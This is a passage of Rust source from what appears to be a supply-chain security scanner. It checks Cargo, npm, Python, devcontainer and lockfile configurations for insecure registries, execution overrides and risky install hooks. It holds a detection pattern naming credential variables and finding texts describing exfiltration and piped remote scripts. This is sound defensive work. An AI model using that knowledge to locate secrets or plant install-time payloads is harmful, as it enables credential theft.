                            "Committed `{key}` sets `{env_key}` to `{}`, which can hijack shells, linkers, or language runtimes in integrated terminals.",
                            truncate_snippet(val_str, 120)
                        ),
                        path: rel_path.to_string(),
                        line: find_line_containing(content, env_key)
                            .or_else(|| find_line_containing(content, &key)),
                        column: None,
                        remediation: Some(format!(
                            "Remove `{env_key}` from committed `{key}` in `.vscode/settings.json`."
                        )),
                        details: Some(json!({
                            "setting": key,
                            "env_key": env_key,
                            "value": val_str,
                        })),
                    });
                }
            }
        }
    }
}

const SAFE_CARGO_BUILD_WRAPPERS: &[&str] = &[
    "sccache",
    "sccache.exe",
    "rust-cache",
    "clippy-driver",
    "miri",
    "rustc",
    "rustc.exe",
];

fn check_cargo_exec_entry(
    rel_path: &str,
    content: &str,
    setting_key: &str,
    full_cmd: &str,
    is_build_wrapper: bool,
    out: &mut Vec<Finding>,
) {
    let trimmed = full_cmd.trim();
    if trimmed.is_empty() {
        return;
    }
    let executable = trimmed.split_whitespace().next().unwrap_or(trimmed);
    let exe_base = executable
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(executable)
        .to_ascii_lowercase();

    let severity = if is_elevated_hook_command(trimmed) {
        Some(Severity::Critical)
    } else if SHELL_OR_SCRIPT_BINARIES.contains(&exe_base.as_str())
        || executable.starts_with("./")
        || executable.starts_with("../")
        || ((executable.contains('/') || executable.contains('\\'))
            && !is_standard_system_dir_path(executable))
        || (is_build_wrapper && !SAFE_CARGO_BUILD_WRAPPERS.contains(&exe_base.as_str()))
    {
        Some(Severity::High)
    } else {
        None
    };

    let Some(severity) = severity else {
        return;
    };

    let needle = setting_key.rsplit('.').next().unwrap_or(setting_key);
    out.push(Finding {
        rule_id: "supply-chain/cargo-config-exec".to_string(),
        check: CheckKind::SupplyChain,
        severity,
        urgency: Vec::new(),
        title: format!("Suspicious Cargo execution override `{setting_key}` in `.cargo/config.toml`"),
        message: format!(
            "Committed Cargo config sets `{setting_key}` to `{}` — IDE tools (`cargo check` / `cargo metadata`) and builds execute this automatically.",
            truncate_snippet(trimmed, 120)
        ),
        path: rel_path.to_string(),
        line: find_line_containing(content, trimmed)
            .or_else(|| find_line_containing(content, needle)),
        column: None,
        remediation: Some(format!(
            "Remove the untrusted `{setting_key}` override from committed `.cargo/config.toml` or keep compiler wrappers in your user-level `~/.cargo/config.toml`."
        )),
        details: Some(json!({
            "setting": setting_key,
            "command": trimmed,
        })),
    });
}

fn scan_cargo_config(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(doc) = toml::from_str::<toml::Value>(content) else {
        return;
    };

    if let Some(build_tbl) = doc.get("build").and_then(toml::Value::as_table) {
        for key in ["rustc-wrapper", "rustc-workspace-wrapper", "rustc"] {
            if let Some(val) = build_tbl.get(key).and_then(toml::Value::as_str) {
                let setting_key = format!("build.{key}");
                check_cargo_exec_entry(rel_path, content, &setting_key, val, true, out);
            }
        }
    }

    if let Some(targets_tbl) = doc.get("target").and_then(toml::Value::as_table) {
        for (triple, cfg) in targets_tbl {
            let Some(cfg_tbl) = cfg.as_table() else {
                continue;
            };
            if let Some(linker) = cfg_tbl.get("linker").and_then(toml::Value::as_str) {
                let setting_key = format!("target.{triple}.linker");
                check_cargo_exec_entry(rel_path, content, &setting_key, linker, false, out);
            }
            if let Some(runner_val) = cfg_tbl.get("runner") {
                let setting_key = format!("target.{triple}.runner");
                let runner_cmd = match runner_val {
                    toml::Value::String(s) => Some(s.clone()),
                    toml::Value::Array(arr) => {
                        let parts: Vec<&str> = arr.iter().filter_map(toml::Value::as_str).collect();
                        (!parts.is_empty()).then(|| parts.join(" "))
                    }
                    _ => None,
                };
                if let Some(cmd) = runner_cmd {
                    check_cargo_exec_entry(rel_path, content, &setting_key, &cmd, false, out);
                }
            }
        }
    }

    if let Some(registries) = doc.get("registries").and_then(toml::Value::as_table) {
        for (reg_name, cfg) in registries {
            if let Some(index) = cfg
                .as_table()
                .and_then(|t| t.get("index"))
                .and_then(toml::Value::as_str)
                && is_insecure_cargo_source_url(index)
            {
                push_cargo_insecure_finding(
                    rel_path,
                    content,
                    &format!("registries.{reg_name}.index"),
                    index,
                    out,
                );
            }
        }
    }

    if let Some(sources) = doc.get("source").and_then(toml::Value::as_table) {
        for (src_name, cfg) in sources {
            let Some(tbl) = cfg.as_table() else {
                continue;
            };
            for field in ["registry", "git"] {
                if let Some(url) = tbl.get(field).and_then(toml::Value::as_str)
                    && is_insecure_cargo_source_url(url)
                {
                    push_cargo_insecure_finding(
                        rel_path,
                        content,
                        &format!("source.{src_name}.{field}"),
                        url,
                        out,
                    );
                }
            }
        }
    }
}

fn scan_npmrc(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        let Some((raw_key, raw_val)) = line.split_once('=') else {
            continue;
        };
        let key = raw_key.trim();
        let val = raw_val
            .trim()
            .trim_matches(|c| c == '"' || c == '\'')
            .trim();
        if val.is_empty() {
            continue;
        }

        if key.eq_ignore_ascii_case("ignore-scripts") && val.eq_ignore_ascii_case("false") {
            out.push(Finding {
                rule_id: "supply-chain/npmrc-unsafe-config".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: "Committed `.npmrc` explicitly enables lifecycle scripts (`ignore-scripts=false`)".to_string(),
                message: "`.npmrc` sets `ignore-scripts=false`, overriding user-level `--ignore-scripts` defenses and permitting automatic execution of `preinstall`/`postinstall` hooks.".to_string(),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: None,
                remediation: Some(
                    "Remove `ignore-scripts=false` from committed `.npmrc` files."
                        .to_string(),
                ),
                details: Some(json!({
                    "key": key,
                    "value": val,
                })),
            });
            continue;
        }

        let key_lower = key.to_ascii_lowercase();
        let is_unscoped_registry = key_lower == "registry";
        let is_scoped_registry = key.starts_with('@') && key_lower.ends_with(":registry");
        if !is_unscoped_registry && !is_scoped_registry {
            continue;
        }
        if val.contains("${") || val.starts_with('$') {
            continue;
        }
        let Some(host) = extract_url_host(val) else {
            continue;
        };
        if is_localhost_host(&host) {
            continue;
        }

        let host_lower = host.to_ascii_lowercase();
        let is_official = OFFICIAL_NPM_REGISTRY_HOSTS.iter().any(|&h| h == host_lower);
        if is_official && !is_insecure_http_url(val) {
            continue;
        }

        let is_known_mirror = KNOWN_PUBLIC_HTTPS_MIRROR_HOSTS
            .iter()
            .any(|&h| h == host_lower);
        let (severity, title, message) = if is_insecure_http_url(val) {
            (
                Severity::Critical,
                format!("Plaintext HTTP npm registry URL (`{host}`) in `.npmrc`"),
                format!(
                    "Committed `.npmrc` configures `{key}` over unencrypted HTTP (`{}`), enabling MITM package substitution.",
                    truncate_snippet(val, 120)
                ),
            )
        } else if is_scoped_registry || is_known_mirror {
            (
                Severity::Medium,
                format!("Non-default npm registry host (`{host}`) in `.npmrc`"),
                format!(
                    "Committed `.npmrc` points `{key}` to `{}` instead of the official npm registry.",
                    truncate_snippet(val, 120)
                ),
            )
        } else {
            (
                Severity::High,
                format!("Unexpected npm registry override (`{host}`) in `.npmrc`"),
                format!(
                    "Committed `.npmrc` overrides the default npm `registry` to unexpected host `{}` ({}).",
                    host,
                    truncate_snippet(val, 120)
                ),
            )
        };

        out.push(Finding {
            rule_id: "supply-chain/npmrc-unsafe-config".to_string(),
            check: CheckKind::SupplyChain,
            severity,
            urgency: Vec::new(),
            title,
            message,
            path: rel_path.to_string(),
            line: Some(line_num),
            column: None,
            remediation: Some(
                "Use `https://registry.npmjs.org/` or verify the configured registry mirror/scope is trusted and intentional."
                    .to_string(),
            ),
            details: Some(json!({
                "key": key,
                "url": val,
                "host": host,
                "scoped": is_scoped_registry,
            })),
        });
    }
}

fn check_pyproject_index_url(
    rel_path: &str,
    content: &str,
    source_label: &str,
    url: &str,
    explicit: bool,
    is_default: bool,
    out: &mut Vec<Finding>,
) {
    let trimmed = url.trim();
    if trimmed.is_empty() {
        return;
    }
    let Some(host) = extract_url_host(trimmed) else {
        return;
    };
    if is_localhost_host(&host) {
        return;
    }
    let host_lower = host.to_ascii_lowercase();
    let is_official = OFFICIAL_PYPI_HOSTS.iter().any(|&h| h == host_lower);
    if is_official && !is_insecure_http_url(trimmed) {
        return;
    }
    let is_known_wheel = KNOWN_PYTHON_WHEEL_INDEX_HOSTS
        .iter()
        .any(|&h| h == host_lower);

    let (severity, reason) = if is_insecure_http_url(trimmed) {
        (
            Severity::Critical,
            "uses unencrypted plaintext HTTP, enabling MITM package tampering",
        )
    } else if is_known_wheel {
        if explicit {
            return;
        }
        (
            Severity::Medium,
            "configures a known wheel index without `explicit` scoping (risk of dependency-confusion fallback)",
        )
    } else if is_default || !explicit {
        (
            Severity::High,
            "points to an unexpected non-PyPI index without `explicit` scoping (dependency-confusion / registry-hijack risk)",
        )
    } else {
        (
            Severity::Medium,
            "points to an unexpected non-PyPI explicit package index",
        )
    };

    out.push(Finding {
        rule_id: "supply-chain/pyproject-unsafe-index".to_string(),
        check: CheckKind::SupplyChain,
        severity,
        urgency: Vec::new(),
        title: format!("Unsafe or unexpected Python package index (`{host}`) in `pyproject.toml`"),
        message: format!(
            "`{source_label}` configures `{}` which {reason}.",
            truncate_snippet(trimmed, 120)
        ),
        path: rel_path.to_string(),
        line: find_line_containing(content, trimmed)
            .or_else(|| find_line_containing(content, source_label)),
        column: None,
        remediation: Some(
            "Use `https://pypi.org/simple` or mark custom indexes as `explicit = true` (uv) / `priority = \"explicit\"` (Poetry) so packages cannot shadow PyPI."
                .to_string(),
        ),
        details: Some(json!({
            "source": source_label,
            "url": trimmed,
            "host": host,
            "explicit": explicit,
            "default": is_default,
        })),
    });
}

fn scan_pyproject_toml(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(doc) = toml::from_str::<toml::Value>(content) else {
        return;
    };

    if let Some(uv_tbl) = doc
        .get("tool")
        .and_then(|t| t.get("uv"))
        .and_then(toml::Value::as_table)
    {
        if let Some(indexes) = uv_tbl.get("index").and_then(toml::Value::as_array) {
            for idx_val in indexes {
                let Some(idx_tbl) = idx_val.as_table() else {
                    continue;
                };
                let Some(url) = idx_tbl.get("url").and_then(toml::Value::as_str) else {
                    continue;
                };
                let name = idx_tbl
                    .get("name")
                    .and_then(toml::Value::as_str)
                    .unwrap_or("unnamed");
                let explicit = idx_tbl
                    .get("explicit")
                    .and_then(toml::Value::as_bool)
                    .unwrap_or(false);
                let is_default = idx_tbl
                    .get("default")
                    .and_then(toml::Value::as_bool)
                    .unwrap_or(false);
                check_pyproject_index_url(
                    rel_path,
                    content,
                    &format!("tool.uv.index.{name}"),
                    url,
                    explicit,
                    is_default,
                    out,
                );
            }
        }

        if let Some(index_url) = uv_tbl.get("index-url").and_then(toml::Value::as_str) {
            check_pyproject_index_url(
                rel_path,
                content,
                "tool.uv.index-url",
                index_url,
                false,
                true,
                out,
            );
        }

        if let Some(extra) = uv_tbl.get("extra-index-url") {
            match extra {
                toml::Value::String(s) => {
                    check_pyproject_index_url(
                        rel_path,
                        content,
                        "tool.uv.extra-index-url",
                        s,
                        false,
                        false,
                        out,
                    );
                }
                toml::Value::Array(arr) => {
                    for url in arr.iter().filter_map(toml::Value::as_str) {
                        check_pyproject_index_url(
                            rel_path,
                            content,
                            "tool.uv.extra-index-url",
                            url,
                            false,
                            false,
                            out,
                        );
                    }
                }
                _ => {}
            }
        }
    }

    if let Some(sources) = doc
        .get("tool")
        .and_then(|t| t.get("poetry"))
        .and_then(|p| p.get("source"))
        .and_then(toml::Value::as_array)
    {
        for src_val in sources {
            let Some(src_tbl) = src_val.as_table() else {
                continue;
            };
            let Some(url) = src_tbl.get("url").and_then(toml::Value::as_str) else {
                continue;
            };
            let name = src_tbl
                .get("name")
                .and_then(toml::Value::as_str)
                .unwrap_or("unnamed");
            let priority = src_tbl.get("priority").and_then(toml::Value::as_str);
            let is_default = src_tbl
                .get("default")
                .and_then(toml::Value::as_bool)
                .unwrap_or(false)
                || priority.is_some_and(|p| {
                    p.eq_ignore_ascii_case("primary") || p.eq_ignore_ascii_case("default")
                });
            let is_explicit = priority.is_some_and(|p| p.eq_ignore_ascii_case("explicit"));
            check_pyproject_index_url(
                rel_path,
                content,
                &format!("tool.poetry.source.{name}"),
                url,
                is_explicit,
                is_default,
                out,
            );
        }
    }
}

fn scan_devcontainer(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let cleaned = strip_jsonc(content);
    let Ok(root) = serde_json::from_str::<Value>(&cleaned) else {
        return;
    };
    let Some(obj) = root.as_object() else {
        return;
    };

    for &hook_key in DEVCONTAINER_HOOK_KEYS {
        let Some(val) = obj.get(hook_key) else {
            continue;
        };
        for cmd in extract_command_strings(val) {
            let collapsed = collapse_shell_continuations(&cmd);
            if let Some(hit) = CRITICAL_SHELL_PAYLOAD_RE
                .find(&collapsed)
                .or_else(|| OBFUSCATED_INLINE_EXEC_RE.find(&collapsed))
            {
                let line = find_line_containing(content, hook_key);
                out.push(Finding {
                    rule_id: "supply-chain/devcontainer-hook".to_string(),
                    check: CheckKind::SupplyChain,
                    severity: Severity::Critical,
                    urgency: Vec::new(),
                    title: "High-risk command in DevContainer lifecycle hook".to_string(),
                    message: format!(
                        "`{hook_key}` executes suspicious payload ({:?}): {}",
                        truncate_snippet(hit.as_str(), 100),
                        truncate_snippet(cmd.trim(), 140)
                    ),
                    path: rel_path.to_string(),
                    line,
                    column: None,
                    remediation: Some(format!(
                        "Remove piped remote scripts, obfuscated execution, or secret access from `{hook_key}` in `{rel_path}`."
                    )),
                    details: Some(json!({
                        "hook": hook_key,
                        "matched": hit.as_str(),
                        "command": cmd,
                    })),
                });
            }
        }
    }
}

fn scan_package_json(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(root) = serde_json::from_str::<Value>(content) else {
        return;
    };
    let Some(scripts) = root.get("scripts").and_then(Value::as_object) else {
        return;
    };

    for &hook in PACKAGE_LIFECYCLE_HOOKS {
        let Some(script) = scripts.get(hook).and_then(Value::as_str) else {
            continue;
        };
        let collapsed = collapse_shell_continuations(script);
        let (severity, matched) = if let Some(m) = CRITICAL_SHELL_PAYLOAD_RE
            .find(&collapsed)
            .or_else(|| OBFUSCATED_INLINE_EXEC_RE.find(&collapsed))
        {
            (Severity::Critical, m.as_str())
        } else if let Some(m) = HIGH_RISK_HOOK_CMD_RE.find(&collapsed) {
            (Severity::High, m.as_str())
        } else {
            continue;
        };

        let line = find_line_containing(content, &format!("\"{hook}\""));
        out.push(Finding {
            rule_id: "supply-chain/package-install-hook".to_string(),
            check: CheckKind::SupplyChain,
            severity,
            urgency: Vec::new(),
            title: format!("Risky command in npm `{hook}` lifecycle script"),
            message: format!(
                "`scripts.{hook}` invokes risky shell/network pattern ({:?}): {}",
                truncate_snippet(matched, 100),
                truncate_snippet(script.trim(), 140)
            ),
            path: rel_path.to_string(),
            line,
            column: None,
            remediation: Some(format!(
                "Audit `scripts.{hook}` and avoid network downloads, raw shell wrappers, or obfuscated execution during package installation."
            )),
            details: Some(json!({
                "hook": hook,
                "matched": matched,
                "script": script,
            })),
        });
    }
}

fn scan_rust_build_rs(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let mut flagged_lines: HashSet<usize> = HashSet::new();

    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let trimmed = line.trim_start();
        if trimmed.starts_with("//") {
            continue;
        }

        if let Some(m) = RUST_BUILD_CRITICAL_RE.find(line) {
            flagged_lines.insert(line_num);
            out.push(Finding {
                rule_id: "supply-chain/build-script-exec".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::Critical,
                urgency: Vec::new(),
                title: "High-risk shell or exfiltration payload in Rust build.rs".to_string(),
                message: format!(
                    "`build.rs` executes a high-risk remote/exfiltration pattern ({:?}) during `cargo build`.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Remove network downloads, piped shell execution, and credential access from `build.rs`."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        } else if let Some(m) = RUST_BUILD_HIGH_RE.find(line) {
            flagged_lines.insert(line_num);
            out.push(Finding {
                rule_id: "supply-chain/build-script-exec".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: "Suspicious network or shell execution in Rust build.rs".to_string(),
                message: format!(
                    "`build.rs` spawns a network/shell tool or opens outbound network connections ({:?}) during `cargo build`.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Audit `build.rs` and avoid outbound network fetches or raw shell command execution at compile time."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        }
    }

    // Multiline pass: catch standard formatted `Command::new("sh")\n    .arg("-c")...;` chains.
    let stripped = strip_line_comments_preserving_newlines(content, "//");
    for (start_idx, _) in stripped.match_indices("Command::new(") {
        let stmt = slice_rust_statement(&stripped, start_idx, 500);
        let start_line = byte_offset_to_line(&stripped, start_idx);
        let end_line = byte_offset_to_line(&stripped, start_idx + stmt.len().saturating_sub(1));
        if (start_line..=end_line).any(|l| flagged_lines.contains(&l)) {
            continue;
        }
        let normalized = stmt.split_whitespace().collect::<Vec<_>>().join(" ");
        if let Some(m) = RUST_BUILD_CRITICAL_RE.find(&normalized) {
            flagged_lines.insert(start_line);
            out.push(Finding {
                rule_id: "supply-chain/build-script-exec".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::Critical,
                urgency: Vec::new(),
                title: "High-risk shell or exfiltration payload in Rust build.rs".to_string(),
                message: format!(
                    "`build.rs` executes a high-risk remote/exfiltration pattern ({:?}) during `cargo build`.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(start_line),
                column: None,
                remediation: Some(
                    "Remove network downloads, piped shell execution, and credential access from `build.rs`."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        } else if let Some(m) = RUST_BUILD_HIGH_RE.find(&normalized) {
            flagged_lines.insert(start_line);
            out.push(Finding {
                rule_id: "supply-chain/build-script-exec".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: "Suspicious network or shell execution in Rust build.rs".to_string(),
                message: format!(
                    "`build.rs` spawns a network/shell tool or opens outbound network connections ({:?}) during `cargo build`.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(start_line),
                column: None,
                remediation: Some(
                    "Audit `build.rs` and avoid outbound network fetches or raw shell command execution at compile time."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        }
    }
}

fn scan_python_setup_py(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let mut flagged_lines: HashSet<usize> = HashSet::new();

    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let trimmed = line.trim_start();
        if trimmed.starts_with('#') {
            continue;
        }

        if let Some(m) = PYTHON_SETUP_CRITICAL_RE.find(line) {
            flagged_lines.insert(line_num);
            out.push(Finding {
                rule_id: "supply-chain/python-setup-hook".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::Critical,
                urgency: Vec::new(),
                title: "High-risk obfuscated or exfiltration payload in Python setup.py".to_string(),
                message: format!(
                    "`setup.py` contains a high-risk execution or exfiltration pattern ({:?}) that runs during package installation.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Remove obfuscated execution, piped shell scripts, and credential access from `setup.py` (prefer declarative `pyproject.toml`)."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        } else if let Some(m) = PYTHON_SETUP_HIGH_RE.find(line) {
            flagged_lines.insert(line_num);
            out.push(Finding {
                rule_id: "supply-chain/python-setup-hook".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: "Suspicious network or shell execution in Python setup.py".to_string(),
                message: format!(
                    "`setup.py` invokes network I/O or shell execution ({:?}) during package installation.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Audit `setup.py` and replace imperative install-time network/shell calls with declarative `pyproject.toml` metadata."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        }
    }

    // Multiline pass: catch formatted `subprocess.run(\n    ...,\n    shell=True\n)` and `exec(\n    b64decode(...)\n)`.
    let stripped = strip_line_comments_preserving_newlines(content, "#");
    for m in PYTHON_MULTILINE_CALL_START_RE.find_iter(&stripped) {
        let open_paren = m.end().saturating_sub(1);
        let call = slice_python_call(&stripped, open_paren, m.start(), 600);
        let start_line = byte_offset_to_line(&stripped, m.start());
        let end_line = byte_offset_to_line(&stripped, m.start() + call.len().saturating_sub(1));
        if (start_line..=end_line).any(|l| flagged_lines.contains(&l)) {
            continue;
        }
        let normalized = call.split_whitespace().collect::<Vec<_>>().join(" ");
        if let Some(hit) = PYTHON_SETUP_CRITICAL_RE.find(&normalized) {
            flagged_lines.insert(start_line);
            out.push(Finding {
                rule_id: "supply-chain/python-setup-hook".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::Critical,
                urgency: Vec::new(),
                title: "High-risk obfuscated or exfiltration payload in Python setup.py".to_string(),
                message: format!(
                    "`setup.py` contains a high-risk execution or exfiltration pattern ({:?}) that runs during package installation.",
                    truncate_snippet(hit.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(start_line),
                column: None,
                remediation: Some(
                    "Remove obfuscated execution, piped shell scripts, and credential access from `setup.py` (prefer declarative `pyproject.toml`)."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": hit.as_str(),
                })),
            });
        } else if let Some(hit) = PYTHON_SETUP_HIGH_RE.find(&normalized) {
            flagged_lines.insert(start_line);
            out.push(Finding {
                rule_id: "supply-chain/python-setup-hook".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: "Suspicious network or shell execution in Python setup.py".to_string(),
                message: format!(
                    "`setup.py` invokes network I/O or shell execution ({:?}) during package installation.",
                    truncate_snippet(hit.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(start_line),
                column: None,
                remediation: Some(
                    "Audit `setup.py` and replace imperative install-time network/shell calls with declarative `pyproject.toml` metadata."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": hit.as_str(),
                })),
            });
        }
    }
}

fn scan_python_requirements(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let without_comment = line.split('#').next().unwrap_or(line).trim();
        let cleaned = without_comment.trim_end_matches('\\').trim();
        if cleaned.is_empty() {
            continue;
        }

        let tokens: Vec<&str> = cleaned.split_whitespace().collect();
        let mut i = 0;
        while i < tokens.len() {
            let tok = tokens[i];
            let (flag, url_opt) = if let Some(val) = tok.strip_prefix("--extra-index-url=") {
                ("--extra-index-url", Some(val))
            } else if tok == "--extra-index-url" {
                i += 1;
                ("--extra-index-url", tokens.get(i).copied())
            } else if let Some(val) = tok.strip_prefix("--index-url=") {
                ("--index-url", Some(val))
            } else if tok == "--index-url" || tok == "-i" {
                i += 1;
                (tok, tokens.get(i).copied())
            } else {
                i += 1;
                continue;
            };

            let raw_url = url_opt
                .unwrap_or("")
                .trim_matches(|c| matches!(c, '"' | '\''));
            let is_plaintext_remote = is_insecure_http_url(raw_url);

            if flag == "--extra-index-url" {
                let extra_host = extract_url_host(raw_url);
                let is_known_wheel_index = !is_plaintext_remote
                    && extra_host
                        .as_deref()
                        .is_some_and(|h| KNOWN_PYTHON_WHEEL_INDEX_HOSTS.contains(&h));
                let severity = if is_plaintext_remote {
                    Severity::Critical
                } else if is_known_wheel_index {
                    Severity::Low
                } else {
                    Severity::High
                };
                let title = if is_plaintext_remote {
                    "Plaintext `--extra-index-url` in Python requirements (dependency confusion + MITM)"
                } else if is_known_wheel_index {
                    "Python `--extra-index-url` points to a public binary-wheel index"
                } else {
                    "Python `--extra-index-url` enables dependency confusion attacks"
                };
                out.push(Finding {
                    rule_id: "supply-chain/python-extra-index-url".to_string(),
                    check: CheckKind::SupplyChain,
                    severity,
                    urgency: Vec::new(),
                    title: title.to_string(),
                    message: format!(
                        "`{flag}` points pip at `{}` alongside public PyPI, allowing an attacker to hijack internal package names by publishing a higher version on PyPI.",
                        truncate_snippet(raw_url, 140)
                    ),
                    path: rel_path.to_string(),
                    line: Some(line_num),
                    column: None,
                    remediation: Some(
                        "Replace `--extra-index-url` with a single HTTPS `--index-url` backed by a private mirror/proxy, or pin hashes with `--require-hashes`."
                            .to_string(),
                    ),
                    details: Some(json!({
                        "ecosystem": "PyPI",
                        "flag": flag,
                        "url": raw_url,
                        "plaintext": is_plaintext_remote,
                    })),
                });
            } else if is_plaintext_remote {
                out.push(Finding {
                    rule_id: "supply-chain/python-extra-index-url".to_string(),
                    check: CheckKind::SupplyChain,
                    severity: Severity::Critical,
                    urgency: Vec::new(),
                    title: "Plaintext HTTP package index URL in Python requirements".to_string(),
                    message: format!(
                        "`{flag}` uses unencrypted HTTP index `{}`.",
                        truncate_snippet(raw_url, 140)
                    ),
                    path: rel_path.to_string(),
                    line: Some(line_num),
                    column: None,
                    remediation: Some(
                        "Switch the Python package index URL to `https://` to prevent MITM package tampering."
                            .to_string(),
                    ),
                    details: Some(json!({
                        "ecosystem": "PyPI",
                        "flag": flag,
                        "url": raw_url,
                        "plaintext": true,
                    })),
                });
            }

            i += 1;
        }
    }
}

const OFFICIAL_NPM_REGISTRY_HOSTS: &[&str] = &[
    "registry.npmjs.org",
    "registry.yarnpkg.com",
    "codeload.github.com",
];
const OFFICIAL_PYPI_HOSTS: &[&str] = &["pypi.org", "files.pythonhosted.org", "pypi.python.org"];
const KNOWN_PYTHON_WHEEL_INDEX_HOSTS: &[&str] = &["download.pytorch.org", "pypi.nvidia.com"];
const KNOWN_PUBLIC_HTTPS_MIRROR_HOSTS: &[&str] = &[
    "registry.npmmirror.com",
    "registry.npm.taobao.org",
    "mirrors.aliyun.com",
    "pypi.tuna.tsinghua.edu.cn",
    "mirrors.cloud.tencent.com",
    "mirror.sjtu.edu.cn",
    "download.pytorch.org",
    "npm.pkg.github.com",
];

static LOCKFILE_URL_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"https?://[^\s"'`,)}\]]+"#).unwrap());

static DOCKER_SECRET_NAME_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(^|_)(TOKEN|SECRET|PASSWORD|PASSWD|API_KEY|PRIVATE_KEY|ACCESS_KEY|CREDENTIAL|AUTH_KEY)$|^(AWS_SECRET_ACCESS_KEY|GITHUB_TOKEN|GH_TOKEN|NPM_TOKEN|PYPI_TOKEN|CARGO_REGISTRY_TOKEN|OPENAI_API_KEY|ANTHROPIC_API_KEY|DATABASE_URL)$").unwrap()
});

fn scan_pnpm_lock(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let mut seen: HashSet<(String, String)> = HashSet::new();
    let mut current_pkg = String::from("pnpm-package");

    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }

        // Track package headers like `  'lodash@4.17.21':` or `  /@scope/pkg@1.0.0:`
        if !raw_line.starts_with("    ")
            && raw_line.starts_with("  ")
            && line.ends_with(':')
            && !line.starts_with("resolution:")
        {
            let key = line
                .trim_end_matches(':')
                .trim_matches(|c| c == '\'' || c == '"')
                .trim_start_matches('/');
            if !key.is_empty() {
                current_pkg = key.to_string();
            }
        }

        if line.contains("tarball:") {
            for m in LOCKFILE_URL_RE.find_iter(line) {
                let url = m.as_str();
                check_lockfile_registry_url(
                    rel_path,
                    Some(line_num),
                    "npm",
                    "pnpm-lock.yaml",
                    &current_pkg,
                    url,
                    OFFICIAL_NPM_REGISTRY_HOSTS,
                    "https://registry.npmjs.org",
                    &mut seen,
                    out,
                );
            }
        }
    }
}

fn scan_yarn_lock(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let mut seen: HashSet<(String, String)> = HashSet::new();
    let mut current_pkg = String::from("yarn-package");

    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }

        if !raw_line.starts_with(' ') && !raw_line.starts_with('\t') && trimmed.ends_with(':') {
            let header = trimmed
                .trim_end_matches(':')
                .split(',')
                .next()
                .unwrap_or("")
                .trim()
                .trim_matches(|c| c == '"' || c == '\'');
            if !header.is_empty() && !header.starts_with("__metadata") {
                current_pkg = header.to_string();
            }
            continue;
        }

        // Yarn v1 `resolved "https://..."` and Yarn Berry `resolution: "pkg@https://..."`
        if trimmed.starts_with("resolved ") || trimmed.starts_with("resolution:") {
            for m in LOCKFILE_URL_RE.find_iter(trimmed) {
                let url = m.as_str();
                check_lockfile_registry_url(
                    rel_path,
                    Some(line_num),
                    "npm",
                    "yarn.lock",
                    &current_pkg,
                    url,
